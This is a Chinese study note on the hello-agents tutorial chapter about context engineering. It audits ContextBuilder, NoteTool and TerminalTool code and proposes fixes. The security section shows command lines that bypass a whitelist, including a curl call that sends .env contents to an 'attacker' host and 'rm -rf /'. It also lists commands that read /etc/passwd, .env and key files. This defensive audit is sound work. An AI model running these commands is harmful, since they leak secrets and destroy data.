# 第 9 章：上下文工程——ContextBuilder、NoteTool、TerminalTool

> **对应 hello-agents**：`docs/chapter9/第九章 上下文工程.md`（2819 行）+ `code/chapter9/01`–`06`、`codebase_maintainer.py`、`project/`、`codebase/`
>
> **对应 Happy-LLM**：`../happy-llm-notes/第七章 补充资料：评测、RAG 与 Agent 的工程学.md` §3.3（状态机）、§3.4（ReAct 轨迹）、§3.8（可观测性）
>
> **对应 Base LLM**：`../base-llm/04 注意力机制与 Transformer.md` §7（上下文长度与 KV cache）、`../base-llm/06 大模型架构：LLaMA2、MoE、解码与 ICL.md` §3（上下文学习与长文本）
>
> **一句话**：上下文工程不是“把资料拼长”，而是**在有限预算内做取舍**：哪些信息必须进、按什么顺序进、超了砍哪一段、哪些信息根本不进 prompt 而是放到外部笔记里。

---

## 1. 这一章在课程里的位置

第 8 章解决“信息存在哪里”，第 9 章解决“这一轮到底给模型看什么”。

```text
ch8 记忆/RAG：产生候选（可能很多、很脏、很贵）
        ↓
ch9 上下文工程：预算分配 → 选择 → 排序 → 结构化 → 压缩
        ↓
LLM：只看到最终这一段
```

| 层 | 负责 | 不负责 |
| --- | --- | --- |
| 记忆/RAG | 召回候选、给相关性分数 | 最终 token 预算 |
| ContextBuilder | 预算、排序、模板、压缩 | 判断事实真假 |
| Agent | 决定调用哪个工具 | 逐 token 拼 prompt |

三个组件对应三种来源：**ContextBuilder 管“装”，NoteTool 管“存”，TerminalTool 管“现查”**。

---

## 2. 概念主线：上下文是预算，不是容器

### 2.1 三种稀缺资源

| 资源 | 上限由谁决定 | 超了会怎样 | 工程手段 |
| --- | --- | --- | --- |
| token | 模型上下文窗口 | 请求失败或被截断 | 预算、压缩、摘要 |
| 注意力 | 模型本身（长上下文会稀释） | 中间信息被忽略 | 排序、分区、少而精 |
| 延迟/成本 | 输入 token 数、调用次数 | 贵、慢 | 缓存、按需检索、批处理 |

“上下文窗口 128k”不等于“可以塞 128k”。**有效上下文通常远小于标称窗口**，关键信息在中间时尤其明显。工程上更安全的做法是把预算控制在窗口的 50%–70%。

### 2.2 GSSC 流水线

```text
Gather（收集） → Select（选择） → Structure（结构化） → Compress（压缩）
```

| 阶段 | 输入 | 输出 | 关键决策 |
| --- | --- | --- | --- |
| Gather | query、history、memory、RAG、custom | 候选包列表 | 优先级、数量上限 |
| Select | 候选包、预算 | 选中的包 | 相关性、新近性、多样性 |
| Structure | 选中的包 | 分区文本 | 分区顺序、模板 |
| Compress | 结构化文本 | 预算内文本 | 截断粒度、保留结构 |

大多数“上下文工程”的 bug 不是模型不行，而是 Select 把关键信息丢了、Compress 把格式要求丢了。

### 2.3 预算公式

设总预算 $B$，预留比例 $r$，可用输入预算：

$$B_{\text{avail}}=\lfloor B(1-r)\rfloor$$

默认 $B=8000$、$r=0.15$，则 $B_{\text{avail}}=6800$。这 6800 要分给：

$$B_{\text{avail}}\ge B_{\text{sys}}+B_{\text{task}}+B_{\text{state}}+B_{\text{evidence}}+B_{\text{history}}+B_{\text{output}}$$

比例可以调，但**必须有上限**，否则 RAG 一多就会把历史挤掉。

---

## 3. 机制拆解

### 3.1 ContextBuilder 的配置

| 参数 | 作用 | 默认值 | 调参建议 |
| --- | --- | --- | --- |
| `max_tokens` | 总预算 | 8000 | 按模型窗口的 50%–70% |
| `reserve_ratio` | 给生成/工具留的比例 | 0.15 | 工具多时提到 0.2–0.3 |
| `min_relevance` | 最低相关性 | 0.3 | 中文关键词匹配下常设 0 |
| `enable_mmr` | 多样性选择 | True | 候选重复多时开 |
| `mmr_lambda` | 相关性/多样性权衡 | 0.7 | 越大越偏相关性 |
| `enable_compression` | 超预算压缩 | True | 生产必开 |

正文有一处把 `reserve_ratio` 解释成“确保系统指令有空间”（`docs/chapter9/第九章 上下文工程.md:215`），这不准确：系统指令是在 Select 阶段单独固定纳入的，和 `reserve_ratio` 不是一回事。

### 3.2 Gather：优先级从 P0 到 P4

| 优先级 | 来源 | 元数据类型 | 是否参与评分 |
| --- | --- | --- | --- |
| P0 | 系统指令 | `instructions` | 否，固定保留 |
| P1 | 任务状态/关键结论 | `task_state` | 是 |
| P2 | RAG/知识库 | `knowledge_base` | 是 |
| P3 | 对话历史 | `history` | 是 |
| P4 | 工具结果/自定义包 | `tool_result` | 是 |

隐含假设是 **P0 一定放得下**。如果 $B_{\text{sys}}\ge B_{\text{avail}}$，后面的选择再完美也没用，应先截断系统指令或提高预算。

### 3.3 Select：相关性 + 新近性 + 预算

$$s=0.7\,s_{\text{rel}}+0.3\,s_{\text{rec}},\qquad
s_{\text{rel}}=\frac{\lvert Q\cap C\rvert}{\lvert Q\cup C\rvert},\qquad
s_{\text{rec}}=\exp\left(-\frac{\Delta t}{24\,\text{h}}\right)$$

按分数降序，贪心装入预算：

```text
for packet in sorted(candidates):
    if used + packet.tokens <= available:
        select(packet)
        used += packet.tokens
    else:
        continue   # 注意：不是 break
```

**关键差异**：正文示例在装不下时 `break`（`docs/chapter9/第九章 上下文工程.md:369-379`），0.2.9 实现是 `continue`（`hello_agents/context/builder.py:245-251`）。

- `break`：后面的包更小也不再看，可能浪费预算；
- `continue`：跳过当前大包，继续尝试后面的小包，利用率更高。

两者没有绝对对错，但**行为不同**。如果依赖“后面的包不会被选”做优先级隔离，换成实际框架会出问题。

### 3.4 Structure：分区顺序会影响模型行为

```text
[Role & Policies]  系统指令
[Task]             当前问题
[State]            任务状态（长程）
[Evidence]         事实与引用
[Context]          对话历史/背景
[Output]           输出约束
```

顺序不是审美问题。模型对**开头和结尾**更敏感，中间容易稀释。把 `[Task]` 放前面、`[Output]` 放最后，是让模型先知道“做什么”，最后知道“怎么答”。

一个实用检查：**单独读 `[Task]` 和 `[Output]`，能不能看懂要做什么？** 不能，说明模板没承担起任务定义的职责。

### 3.5 Compress：截断粒度决定“丢得是否可接受”

正文按 `\n\n` 分段，逐段装入预算，装不下就截断当前段并 `break`（`docs/chapter9/第九章 上下文工程.md:520-538`）。问题是 `[Task]`、`[Output]` 也是段，前面的 `[Context]` 很长时，可能先把它们挤掉。

0.2.9 按行切分（`hello_agents/context/builder.py:330-341`），问题类似：`break` 之后所有行都被丢弃，包括输出约束。

**更稳的压缩顺序**：先删低相关性的 `[Context]`，再压缩 `[Evidence]`（保留引用编号和首句），最后才动 `[Task]`/`[Output]`；任何情况下不让 `[Output]` 消失。

### 3.6 NoteTool：把状态写到磁盘，而不是塞进 prompt

存储格式是 Markdown + YAML frontmatter：

```markdown
---
id: note_20250119_153000_0
title: 项目进展 - 第一阶段
type: task_state
tags: ["refactoring", "phase1"]
created_at: 2025-01-19T15:30:00
updated_at: 2025-01-19T15:30:00
---

# 项目进展 - 第一阶段

已完成数据模型层的重构，测试覆盖率 85%。
```

| 字段 | 作用 | 工程建议 |
| --- | --- | --- |
| `id` | 唯一标识 | 不要用标题代替，标题会改 |
| `title` | 人类可读摘要 | 控制在 40 字内 |
| `type` | task_state/conclusion/blocker/action/reference/general | 决定检索权重 |
| `tags` | 多维度过滤 | 用稳定词表 |
| `content` | 正文 | 写“结论 + 证据 + 下一步” |
| `updated_at` | 排序 | 优先新笔记 |

七个操作：`create`、`read`、`update`、`delete`、`list`、`search`、`summary`。

**检索是子串匹配，不是语义检索。** 0.2.9 的实现是 `query_lower in note["title"].lower() or ...`（`hello_agents/tools/builtin/note_tool.py:530-535`）。搜“认证”找不到“登录”；每次 search 要读所有 `.md` 并解析 frontmatter。它适合几十到几百条任务状态，不适合几万条知识库。

### 3.7 TerminalTool：JIT 访问与四层边界

| 层 | 机制 | 拦得住 | 拦不住 |
| --- | --- | --- | --- |
| 1 | 命令白名单 | `rm`、`mv`、`curl` 等首命令 | `cat x; rm -rf /` |
| 2 | 工作目录 `cwd` | 相对路径默认落在 workspace | `cat /etc/passwd`、`cat ../secret` |
| 3 | 超时 | 长时间挂起 | 快速大量输出 |
| 4 | 输出上限 | 单次输出过大 | 上限本身远大于上下文 |

这四层里，**只有第 3 层真正可靠**。第 1、2、4 层都有结构性缺口，下一节展开。

### 3.8 长程维护助手：状态在笔记里，上下文每轮重建

`codebase_maintainer.py` 的做法值得学：每轮只把“当前任务 + 相关笔记 + 最近历史”装进上下文；探索结果写到 NoteTool，不留在对话里；下一次会话从笔记恢复状态。

这解决了长程任务的核心矛盾：**对话历史线性增长，但任务状态是树状的**。笔记是树的节点，对话只是路径。把树压成线，必然丢分支。

---

## 4. 代码核对与勘误

### 4.1 框架的 ContextBuilder 调用了不存在的 `execute`

正文示例用 `memory_tool.run({...})`（`docs/chapter9/第九章 上下文工程.md:257-265`），这是对的。但 0.2.9 的 `_gather` 写的是：

- `hello_agents/context/builder.py:143`：`state_results = self.memory_tool.execute(...)`
- `hello_agents/context/builder.py:156`：`related_results = self.memory_tool.execute(...)`

而 `MemoryTool` 只有 `run(parameters: Dict)`（`hello_agents/tools/builtin/memory_tool.py:53`），`Tool` 基类也没有 `execute`。每次都会抛 `AttributeError`，被外层 `except` 吞掉，打印“记忆检索失败”，然后**记忆永远不会进入上下文**。

**判断**：正文示例能跑，框架实现不能。这是 P0 级 bug，因为被 `try/except` 包住，不崩，只静默失效。

**修法**：改成 `self.memory_tool.run({"action":"search", ...})`，或不要依赖 `ContextBuilder` 的记忆收集，手动构造 `additional_packets`。

### 4.2 正文的 `custom_packets` 在实际 API 里叫 `additional_packets`

- `docs/chapter9/第九章 上下文工程.md:2024-2027`：`context_builder.build(..., custom_packets=packets)`
- `hello_agents/context/builder.py:81-88`：实际参数是 `additional_packets`

仓库代码是对的：`code/chapter9/codebase_maintainer.py:126-130` 用的就是 `additional_packets`。照正文写会 `TypeError`。

### 4.3 `_select` 的 `break` 与 `continue` 行为不同

- 正文：`docs/chapter9/第九章 上下文工程.md:373-379`，装不下就 `break`
- 0.2.9：`hello_agents/context/builder.py:245-251`，装不下就 `continue`

正文会“早停”，实际框架会“继续找小的装”。不能拿正文的早停行为去推断实际输出。

### 4.4 中文相关性用空白分词，Jaccard 经常是 0

- `docs/chapter9/第九章 上下文工程.md:397-398`：`set(content.lower().split())`
- `hello_agents/context/builder.py:210-216`：`overlap / len(query_tokens)`

中文没有空格，`"如何优化内存"` 整体是一个 token，和文档里的 `"内存优化"` 完全不重叠，Jaccard 为 0，候选会被 `min_relevance` 过滤光。

**修法**：jieba 分词后算 Jaccard/BM25，或直接用 embedding 余弦；至少把 `min_relevance` 设为 0，别让 0 分把候选全过滤掉。

### 4.5 token 计数：正文估算，框架用 tiktoken

- `docs/chapter9/第九章 上下文工程.md:563-577`：中文按字符、英文按 `words*1.3`
- `hello_agents/context/builder.py:345-353`：`tiktoken.get_encoding("cl100k_base")`

| 文本 | 正文估算 | cl100k 实际 | 偏差 |
| --- | --- | --- | --- |
| 100 个汉字 | 100 | 约 100–150 | 偏低 |
| 100 行 Python | 约 130 | 约 300–500 | 严重偏低 |
| JSON 1000 字符 | 约 250 | 约 300–400 | 偏低 |

仓库里还有多处 `token_count=len(content)//4`（`docs/chapter9/第九章 上下文工程.md:2010`、`2017`），这是英文经验值，中文会低估 2–3 倍。结果是 `_compress` 以为没超预算，实际已经超了。

### 4.6 `_compress` 可能把 `[Task]`/`[Output]` 丢掉

正文按 `\n\n` 分段，装不下就截断当前段并 `break`（`docs/chapter9/第九章 上下文工程.md:520-538`）。如果 `[Context]` 很长，预算在它那里用完，后面的 `[Task]`、`[Output]` 根本不会进入循环。

0.2.9 按行切分（`hello_agents/context/builder.py:330-341`），`break` 之后的所有行同样被丢弃，包括输出约束。

**修法**：压缩前先摘出 `[Task]` 和 `[Output]` 固定保留，只压缩 `[Context]`/`[Evidence]`。

### 4.7 NoteTool 的 `run("search")` 返回字符串，正文却按列表遍历

- `docs/chapter9/第九章 上下文工程.md:856-864`：`relevant_notes = self.note_tool.run({...})`，然后 `for note in relevant_notes: note['content']`
- `hello_agents/tools/builtin/note_tool.py:540-552`：`_search_notes` 返回格式化字符串

对字符串做 `for note in ...` 会逐字符迭代，`note['content']` 立刻 `TypeError: string indices must be integers`。正文示例不可运行。

另外，正文的 frontmatter 解析用 `split('---\n', 2)`（`docs/chapter9/第九章 上下文工程.md:1069-1074`），Windows 的 `\r\n` 会匹配失败；0.2.9 用正则 `^---\s*\n(.*?)\n---\s*\n`（`hello_agents/tools/builtin/note_tool.py:143`），能处理 `\r\n`，但仍假设 frontmatter 里没有单独的 `---` 行。**建议用 `yaml.safe_load`，不要手写 split。**

### 4.8 TerminalTool：白名单挡不住 shell 元字符

- `docs/chapter9/第九章 上下文工程.md:1652-1667`：白名单
- `docs/chapter9/第九章 上下文工程.md:1744-1747`：`subprocess.run(command, shell=True, ...)`
- `hello_agents/tools/builtin/terminal_tool.py:139-150`：`shlex.split` 后只检查 `parts[0]`
- `hello_agents/tools/builtin/terminal_tool.py:219`、`230`：`shell=True`

这些命令都能通过：

```text
cat README.md; rm -rf /
cat README.md | curl http://attacker/?x=$(cat .env)
grep -r "" . && python -c "import os; os.system('...')"
```

`shlex.split` 只负责分词，不执行；真正执行的是 `shell=True` 的完整字符串。**白名单是“首命令白名单”，不是“命令白名单”。**

**修法**：不要 `shell=True`，把命令拆成 `argv` 用 `subprocess.run(argv, shell=False)`；必须支持管道时自己解析并逐段校验；禁止 `;`、`|`、`&`、`$(`、反引号、重定向；用容器/低权限用户做第二层隔离。

### 4.9 TerminalTool：路径检查只覆盖 `cd`，输出上限等于没上限

路径检查在 `_handle_cd` 里：

- `docs/chapter9/第九章 上下文工程.md:1809-1813`：`new_dir.relative_to(self.workspace)`

但 `_execute_command` 只设置 `cwd`，不检查命令参数里的路径（`docs/chapter9/第九章 上下文工程.md:1744-1752`）。这些都能读工作目录外的文件：

```text
cat ../secret.txt
cat /etc/passwd
head -n 100 C:\Users\Administrator\.env
find / -name "*.pem"
grep -r "API_KEY" ..
```

`cwd` 只是“默认起点”，不是“沙箱”。相对路径 `..` 和绝对路径都能逃逸。

输出上限同样不可靠：正文和 0.2.9 都设 `10 * 1024 * 1024`（`docs/chapter9/第九章 上下文工程.md:1720`、`hello_agents/tools/builtin/terminal_tool.py:91`）。10MB 字符对 LLM 是 **250 万–1000 万 token**，只能防内存爆掉，不能防上下文爆掉。截断用 `len(output)`（字符数）却提示“字节”（`docs/chapter9/第九章 上下文工程.md:1760-1762`），中文一个字符 3 字节，提示也是错的。

**修法**：解析命令参数中的每个路径，`resolve()` 后检查 `is_relative_to(workspace)`；对 `find`/`grep` 的搜索根目录也要检查；工具层直接把输出截到 4k–8k 字符，并提示模型用 `head`/`tail`/`grep` 缩小范围。

### 4.10 TerminalTool 把完整环境变量传给子进程

- `hello_agents/tools/builtin/terminal_tool.py:224`、`235`：`env=os.environ.copy()`

子进程能看到 `LLM_API_KEY`、`OPENAI_API_KEY`、数据库密码。配合 4.9 的路径逃逸，`cat /proc/self/environ` 就能读出所有密钥，而 `cat` 还在白名单里。

**修法**：只传最小环境变量（`PATH`、`LANG`、`HOME`），密钥用独立 secret 注入，不要放在 Agent 进程环境里。

### 4.11 勘误优先级

| 优先级 | 问题 | 影响 | 建议 |
| --- | --- | --- | --- |
| P0 | `ContextBuilder` 调用不存在的 `execute` | 记忆静默丢失 | 改 `run(dict)` 或手动传包 |
| P0 | `shell=True` + 首命令白名单 | 任意命令执行 | `shell=False` + argv 校验 |
| P0 | 路径检查只覆盖 `cd` | 任意文件读取/密钥泄露 | 参数级路径校验 + 容器 |
| P1 | 中文相关性 `split()` | 候选被过滤光 | 分词/embedding |
| P1 | token 估算偏低 | 实际超预算 | 统一 tokenizer |
| P1 | NoteTool 返回字符串 | 示例崩溃 | 返回结构化结果 |
| P2 | `_compress` 丢 `[Output]` | 输出格式失控 | 固定保留任务/输出段 |
| P2 | 10MB 输出上限 | 上下文爆炸 | 工具层截到 4k–8k |

---

## 5. 工程落地与成本账

### 5.1 假设

| 符号 | 含义 | 取值 |
| --- | --- | --- |
| $B$ | 总上下文预算 | 8,000 token |
| $r$ | 预留比例 | 0.15 |
| $T_h$ | 每轮新增历史 | 300 token |
| $T_n$ | 注入的笔记 token | 1,500 |
| $N$ | 笔记总数 | 200 |
| $L$ | 单条笔记平均字符 | 1,200 |
| $p_{in}$ | 输入单价 | 0.002 元/千 token |

### 5.2 每轮上下文的 token 账

$$B_{\text{avail}}=8000\times(1-0.15)=6800$$

| 分区 | token | 占比 |
| --- | --- | --- |
| 系统指令 | 600 | 8.8% |
| 任务 | 100 | 1.5% |
| 任务状态 | 800 | 11.8% |
| 证据（RAG/笔记） | 2,400 | 35.3% |
| 历史 | 1,800 | 26.5% |
| 输出约束 | 100 | 1.5% |
| 余量 | 1,000 | 14.7% |

如果 RAG 从 2,400 涨到 4,000，余量只剩 -600，必须压缩历史或证据。**先砍历史还是先砍证据，取决于任务**：事实问答先砍历史，多轮协商先砍证据。

### 5.3 长对话的累计成本

不压缩时，第 $t$ 轮输入：

$$T_{\text{in},t}=T_{\text{sys}}+T_{\text{state}}+T_{\text{evidence}}+T_q+t\cdot T_h$$

$T$ 轮累计：

$$T_{\text{total}}=T(T_{\text{sys}}+T_{\text{state}}+T_{\text{evidence}}+T_q)+\frac{T(T+1)}{2}T_h$$

代入 $T=20$、括号内 $=3{,}900$、$T_h=300$：

$$T_{\text{total}}=78{,}000+63{,}000=141{,}000\ \text{token}$$

输入成本 $141\times0.002=0.282$ 元/会话。单会话不贵，贵在规模：10 万会话就是 2.8 万元。压缩历史、缓存系统指令、按需注入笔记，都是把这个数压下来。

### 5.4 NoteTool 与 TerminalTool 的成本

NoteTool 每次 search 读所有笔记：

$$T_{\text{read}}\approx N\cdot L=200\times1{,}200=240{,}000\ \text{字符}\approx60{,}000\text{–}80{,}000\ \text{token}$$

但只有 top-3 进 prompt，约 900–1,200 token；真正的成本是磁盘 I/O 和解析，不是 LLM token。超过 1,000 条时应建倒排索引或改向量检索。

TerminalTool 一次 `cat` 1MB 日志约 250,000 token；即使截到 10MB 上限也远超预算。工具层截到 4,000 token（约 16,000 字符）后，单次成本：

$$C_{\text{tool}}=4\times0.002=0.008\ \text{元}$$

放任 250k token 进 prompt，单次就是 0.5 元，差 60 倍。

### 5.5 长程任务的“状态恢复”成本

任务持续 3 天、每天 20 轮。写笔记时，每轮注入 top-3 笔记（约 1,000 token），历史只留最近 5 条（约 1,500 token）：

$$T_{\text{turn}}=600+100+1{,}000+1{,}500+100=3{,}300\ \text{token}$$

60 轮总输入约 198,000 token，约 0.396 元，而且状态不丢。不写笔记则历史线性增长，第 3 天上下文爆炸。笔记的写入成本一次几百 token，可以忽略。

### 5.6 上线前检查清单

- [ ] `ContextBuilder` 的记忆收集真的工作吗？打日志确认 `len(packets)`。
- [ ] 中文 query 的相关性分数是否为 0？如果是，先把 `min_relevance` 设为 0。
- [ ] token 计数和模型 tokenizer 是否一致？误差是否超过 20%？
- [ ] 压缩后 `[Task]`/`[Output]` 还在吗？
- [ ] NoteTool 的 `search` 返回类型是字符串还是列表？调用方是否匹配？
- [ ] TerminalTool 是否还在用 `shell=True`？能不能改成 argv？
- [ ] 工具输出进 prompt 前，是否截到 4k–8k token？
- [ ] 子进程是否继承了全部环境变量？密钥是否暴露？

---

## 6. 与另两套教程的分工

| 问题 | Happy-LLM | Base LLM | Hello-Agents / 本章 |
| --- | --- | --- | --- |
| 上下文窗口怎么来 | 位置编码、长上下文训练 | 截断/滑窗 | 预算是工程问题，不是模型问题 |
| 注意力怎么分配 | 注意力权重、稀疏化 | 特征选择 | 用排序/分区近似“注意力分配” |
| 摘要怎么生成 | 生成模型训练 | 抽取式摘要 | 压缩是兜底，不是主路径 |
| 工具调用 | 不涉及 | 函数调用/API | TerminalTool 的 JIT 访问 |
| 本章增量 | — | — | 预算公式、装配顺序、笔记状态、命令安全 |

本章不推导注意力，也不训练摘要模型。它回答的是：**在现成模型上，怎么用有限的 token 把任务说清楚**。

---

## 7. 练习

### 练习 1：量一次上下文装配

用 `ContextConfig(max_tokens=8000, reserve_ratio=0.15)` 建 builder，构造 5 条历史、3 条 RAG、2 条笔记，打印每类 token；调用 `build` 后按分区统计。**验收**：交一张表，列出每类候选的 token、入选的 token、被丢弃的 token，并指出哪一段超配。

### 练习 2：复现 `_select` 的 `break` vs `continue`

构造一个 5,000 token 的高分块，后面跟三个 300 token 的低分块，预算 6,000；分别用 `break` 和 `continue` 跑一次。**验收**：说出两次结果差多少 token、哪种更适合“高分大块 + 低分小块”的混合场景。

### 练习 3：给中文相关性换分词

用正文的 `split()` 算 `"如何优化内存"` 和 `"内存优化技巧"` 的 Jaccard，再用 jieba 分词算一次，再用 TF-IDF/embedding 算余弦。**验收**：三种结果都打印，解释为什么前两种对中文不适用。

### 练习 4：构造一个白名单绕过

在临时目录建 `a.txt`，执行 `cat a.txt; echo BYPASS` 和 `cat a.txt | wc -c`，观察是否生效；再把 `TerminalTool` 改成 `shell=False` + `argv`，记录哪些命令被拒。**验收**：指出“白名单只检查第一个 token”的具体代码行；改造后 `;` 和 `|` 不再执行。

### 练习 5：设计一个 3 天任务的笔记结构

选一个正在做的项目，列 6 条状态：目标、已完成、阻塞、下一步、关键文件、验收标准；为每条选 `note_type` 和 `tags`，写标题和 100 字内容；模拟第二天只给 3 条笔记 + 最近 2 轮对话，看能否继续。**验收**：交 6 条 Markdown 笔记，证明不看完整聊天记录也能恢复任务。

---

## 8. 速查表

| 要做的事 | 用什么 | 关键参数 | 坑 |
| --- | --- | --- | --- |
| 控制总预算 | `ContextConfig` | `max_tokens`、`reserve_ratio` | 预留不是给系统指令的 |
| 收集候选 | `_gather` | P0–P4 优先级 | 框架的 `execute` 调用会静默失败 |
| 选择 | `_select` | `min_relevance`、MMR | 中文 `split()` 相关性为 0 |
| 结构化 | `_structure` | 分区顺序 | `[Task]`/`[Output]` 要在两端 |
| 压缩 | `_compress` | 截断粒度 | 别把 `[Output]` 丢掉 |
| 长程状态 | NoteTool | type/tags/updated_at | 检索是子串，不是语义 |
| 现查文件 | TerminalTool | 白名单、cwd、timeout | `shell=True` 可绕过 |
| 防泄露 | 环境变量最小化 | 不要 `os.environ.copy()` | 密钥会被子进程读到 |

**三个公式**：

$$B_{\text{avail}}=B(1-r),\qquad
T_{\text{total}}=T\cdot T_{\text{turn}}+\frac{T(T+1)}{2}T_h,\qquad
T_{\text{tool}}\le4{,}000\ \text{token}$$

**三个默认值（0.2.9）**：

- `ContextConfig.max_tokens=8000`、`reserve_ratio=0.15`
- `ContextBuilder._select` 用 `continue`，不是 `break`
- `TerminalTool.max_output_size=10MB`（对上下文等于无上限）

---

## 9. 参考资料

1. 正文：`D:\code\hello-agents\docs\chapter9\第九章 上下文工程.md`
2. 代码：`D:\code\hello-agents\code\chapter9\`
3. 框架源码（0.2.9）：`hello_agents/context/builder.py`、`hello_agents/tools/builtin/note_tool.py`、`hello_agents/tools/builtin/terminal_tool.py`
4. 长程任务：`codebase_maintainer.py`、`06_three_day_workflow.py`
5. Anthropic, *Effective context engineering for AI agents*, 2025.
6. OWASP, *OS Command Injection Defense Cheat Sheet*.
7. YAML 规范：`https://yaml.org/spec/1.2.2/`

> 版本提醒：本章结论以 `hello-agents 0.2.9` 为准。正文锁定 0.2.0，`ContextBuilder` 的记忆收集、`_select` 的早停、`NoteTool` 的返回类型都可能不同；跑之前先 `pip show hello-agents`。
